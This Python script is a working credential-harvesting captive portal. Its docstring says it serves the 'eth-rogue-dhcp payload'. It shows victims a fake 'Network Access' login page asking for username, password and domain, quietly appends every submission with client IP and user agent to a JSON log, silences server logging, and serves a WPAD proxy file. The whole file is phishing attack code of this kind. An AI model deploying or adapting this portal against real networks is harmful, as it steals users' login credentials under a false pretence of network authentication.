#!/usr/bin/env python3
"""Small local portal used by the eth-rogue-dhcp payload.

Serves a dark-styled sign-in page, records submitted credentials as JSON lines
and never prints them to the LCD or console. Only stdlib is used.
"""

import argparse
import datetime
import html
import json
import os
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import parse_qs, urlsplit

PAGE = """<!doctype html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>{title}</title>
<style>
body {{ margin:0; background:#0c0c0d; color:#c8c8c8;
       font:14px/1.5 monospace; }}
.card {{ max-width:340px; margin:9vh auto; padding:24px;
        border:1px solid #2a2a2c; background:#141416; }}
h1 {{ margin:0 0 4px; font-size:17px; color:#e0e0e0; letter-spacing:1px; }}
p {{ margin:0 0 18px; color:#7a7a7e; font-size:12px; }}
label {{ display:block; margin:12px 0 4px; color:#8a8a8e; font-size:11px; }}
input {{ width:100%; box-sizing:border-box; padding:9px; background:#0a0a0b;
        border:1px solid #333; color:#e0e0e0; font:13px monospace; }}
button {{ margin-top:18px; width:100%; padding:10px; background:#1d1d20;
        border:1px solid #4a4a4e; color:#d0d0d0; font:13px monospace;
        cursor:pointer; }}
</style></head><body><div class="card">
<h1>{title}</h1><p>Network access requires authentication.</p>
<form method="post" action="/login">
<label for="username">USERNAME</label>
<input id="username" name="username" autocomplete="off" required>
<label for="password">PASSWORD</label>
<input id="password" name="password" type="password" required>
<label for="domain">DOMAIN (optional)</label>
<input id="domain" name="domain" autocomplete="off">
<button type="submit">CONTINUE</button>
</form></div></body></html>"""

DONE = """<!doctype html><html><head><meta charset="utf-8">
<title>Submitted</title><style>
body {{ margin:0; background:#0c0c0d; color:#c8c8c8; font:14px monospace; }}
.card {{ max-width:340px; margin:9vh auto; padding:24px;
        border:1px solid #2a2a2c; background:#141416; }}
</style></head><body><div class="card"><h1>REQUEST LOGGED</h1>
<p>Your access request was recorded. Please wait.</p>
<p><a href="/" style="color:#7a9e7a">RETURN</a></p></div></body></html>"""

WPAD = 'function FindProxyForURL(url, host) { return "DIRECT"; }\n'


class Portal(BaseHTTPRequestHandler):
    log_path = ""
    title = "Network Access"
    router = ""

    def log_message(self, fmt, *args):
        return

    def send_page(self, body: str, code: int = 200) -> None:
        raw = body.encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(raw)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(raw)

    def do_GET(self) -> None:
        path = urlsplit(self.path).path
        if path in ("/", "/index.html", "/login"):
            self.send_page(PAGE.format(title=html.escape(self.title)))
        elif path == "/wpad.dat":
            raw = WPAD.encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/x-ns-proxy-autoconfig")
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)
        else:
            self.send_page("<h1>NOT FOUND</h1>", 404)

    def do_POST(self) -> None:
        try:
            length = min(int(self.headers.get("Content-Length", "0") or 0), 8192)
        except ValueError:
            length = 0
        raw = self.rfile.read(length).decode("utf-8", "replace")
        fields = {key: value[0][:256]
                  for key, value in parse_qs(raw, keep_blank_values=True).items()
                  if key in ("username", "password", "domain")}
        record = {
            "time": datetime.datetime.now(datetime.timezone.utc).isoformat(
                timespec="seconds"),
            "client": self.client_address[0],
            "user_agent": str(self.headers.get("User-Agent", ""))[:256],
            "path": urlsplit(self.path).path,
            "fields": fields,
        }
        try:
            with open(self.log_path, "a", encoding="utf-8") as handle:
                handle.write(json.dumps(record) + "\n")
                handle.flush()
                os.fsync(handle.fileno())
        except OSError:
            pass
        self.send_page(DONE)


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("--port", type=int, default=80)
    parser.add_argument("--log", required=True)
    parser.add_argument("--router", default="10.99.0.1")
    parser.add_argument("--title", default="Network Access")
    args = parser.parse_args()
    Portal.log_path = str(Path(args.log))
    Portal.router = str(args.router)
    Portal.title = str(args.title)[:60]
    server = ThreadingHTTPServer(("0.0.0.0", args.port), Portal)
    server.serve_forever()


if __name__ == "__main__":
    main()
